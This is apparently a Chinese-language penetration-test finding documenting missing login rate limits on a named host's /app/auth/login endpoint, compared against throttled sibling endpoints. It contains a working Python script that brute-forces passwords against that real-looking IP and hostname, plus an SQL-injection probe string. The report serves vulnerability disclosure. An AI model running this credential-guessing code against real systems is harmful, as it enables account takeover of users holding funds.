# Nova /app/auth/login 无速率限制、无账号锁定（同实例 /admin 有锁、发码有频控）

## 原理 / 为什么要按「同实例对照」证明
「登录无限速」这类结论最容易误判成「平台整体没做频控」。正确做法是在**同一个后端实例**上找两个已实现频控的兄弟端点作对照：

- `/admin/auth/login` → 第 6 次即 `403 账号已锁定，请 15 分钟后再试`
- `/app/auth/sms/send` → 第 2 次即 `2004 Too many requests... in 2 minutes`
- `/app/auth/login` → **1222 次/用户名、累计 7400+ 次，零封禁**

三者共存说明：**频控能力存在，只是没加在 H5 登录面**上。这是「遗漏」而非「平台设计如此」。

## 前置条件
- 无需凭据/验证码；目标 `/app/auth/login` 无 captcha 挑战。
- **必须直连源站 IP 并显式带 Host**（`--noproxy '*'` 或 `http.client` + `ssl._create_unverified_context()`），
  走 mitm 代理会改写/丢包，得到全阴性假结论。
- 执行纪律：本类验证只做「定性 + 有限量」，本文实测用量为 1222 发/用户名级别；换目标时按授权范围自行收敛。

## 复现（Python，三件套：主证据 + 两个对照）
```python
#!/usr/bin/env python3
# 依赖：仅标准库
import http.client, json, ssl, time, statistics, random, string

IP, HOST = "13.207.150.66", "www.novaindia.fit"
CTX = ssl._create_unverified_context()

def post(path, body, timeout=10):
    c = http.client.HTTPSConnection(IP, 443, context=CTX, timeout=timeout)
    c.request("POST", path, body=json.dumps(body),
              headers={"Host": HOST, "Content-Type": "application/json",
                       "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"})
    r = c.getresponse(); raw = r.read(); c.close()
    return r.status, len(raw), raw.decode("utf-8", "replace")

# ① 基线：统一失败形态（记住字节数，作为「已进入口令比对」的证据）
print(post("/app/auth/login", {"username": "admin", "password": "WrongPass!1"}))
#   期望 200 / 91B / {"code":401,"message":"Invalid username or password","data":null,"timestamp":<ms>}

# ② 主证据：同一用户名连打，统计是否出现 403 / 2004 / 验证码
from collections import Counter
stat = Counter()
t0 = time.time()
for i in range(300):                      # 先跑 300 发小样，再决定是否扩大
    s, n, _ = post("/app/auth/login", {"username": "admin", "password": f"Pw{i}!x"})
    stat[(s, n)] += 1
print(stat, round(300 / (time.time() - t0), 1), "rps")
#   命中：Counter({(200, 91): 300}) —— 100% 同一形态，零 403 / 零 2004
#   实测 1222 发/用户名 × 7 个用户名（admin/administrator/root/superadmin/ceopay/indus/nova）全 401

# ③ 对照 A（同实例管理端有锁定）：全新用户名连打 6 次
for i in range(1, 7):
    print("admin-login", i, post("/admin/auth/login", {"username": "zz_probe_new", "password": "x"}))
#   期望 #1–#5 → 200/87B {"code":401,"message":"用户名或密码错误"}
#        #6      → 200/103B {"code":403,"message":"账号已锁定，请 15 分钟后再试"}

# ④ 对照 B（同实例发码有频控）：同一号码连发 2 次
print(post("/app/auth/sms/send", {"phone": "9876543210"}))
print(post("/app/auth/sms/send", {"phone": "9876543210"}))
#   期望 第1次 200/70B {"code":200,"message":"success"}；第2次 200/112B {"code":2004,"message":"Too many requests, please try again in 2 minutes"}

# ⑤ 排除「用户名存在性 oracle」（避免误报精准枚举）
def t(user):
    s = time.perf_counter(); post("/app/auth/login", {"username": user, "password": "x"}); return (time.perf_counter()-s)*1000
A = [t("admin") for _ in range(60)]
B = [t("".join(random.choices(string.ascii_lowercase, k=10))) for _ in range(60)]
print("admin median=%.1f  random median=%.1f" % (statistics.median(A), statistics.median(B)))
#   实测两者 median 均 139ms（min137/p25 138/p75 140/max148），差 -0.1ms，响应体同为 91B
#   ⇒ 无时序 oracle，不得主张「可精准枚举用户名」
```

## 判据表
| 现象 | 结论 |
|---|---|
| 300~1222 发全部同一 `401/91B`，零 403/2004/验证码 | 该端点无失败计数、无锁定、无限速 → 成立 |
| 同实例 `/admin/auth/login` 第 6 次 403 锁定 | 频控能力存在，缺口精确落在 `/app/auth/login` |
| 同实例 `/app/auth/sms/send` 第 2 次 2004 | 同上，进一步排除「平台整体无频控」 |
| `password=[]` / `{}` → 85B `code:5000` | 请求确实被后端反序列化处理（不是被短路） |
| 注入串 `' OR '1'='1` 仍 401 | 参数化查询，无 SQL 分叉（阴性记录） |
| 存在/不存在用户名时序与响应体同形 | **无**存在性 oracle，只主张无限速 |

## 失败常见原因
1. 走平台 mitm 代理 → 连接被掐/响应改写，把「测不到」当「有限速」。
2. 只测 10~20 发就断言无限速 → 很多实现是 20~50 次才锁定；本类结论需要 ≥300 发并跨多个用户名。
3. 用不存在的用户名测 → 部分实现只对存在账号计数。
4. 把「返回 200 而非 429」当无限速证据 → 真正判据是**响应体里没有锁定/限速码**且**行为始终一致**。
5. 并发过高把目标打挂 → 单进程串行 28–42 rps 已足以定性；并发会引入 DoS 风险，不做。

## 影响与边界（诚实）
- 该端点是对**全部 H5 用户**（含持有余额/支付 PIN 的资金账户）的唯一口令校验入口；
  与同平台「重置口令接受 1 字符口令」的强度策略叠加，使在线口令猜测从「不可行」变为「可持续、无限速」。
- 单机单进程实测 28–42 rps（约 250 万次/天），**封顶来自我方单机而非目标限速**，分布式可线性放大。
- 定 **medium**：本轮 7400+ 次全 401，**未命中任何口令**；且无法证明被测用户名存在于 `/app` 用户表
  （无自助注册/无存在性 oracle），所以既没有账号、也没有「可枚举」结论。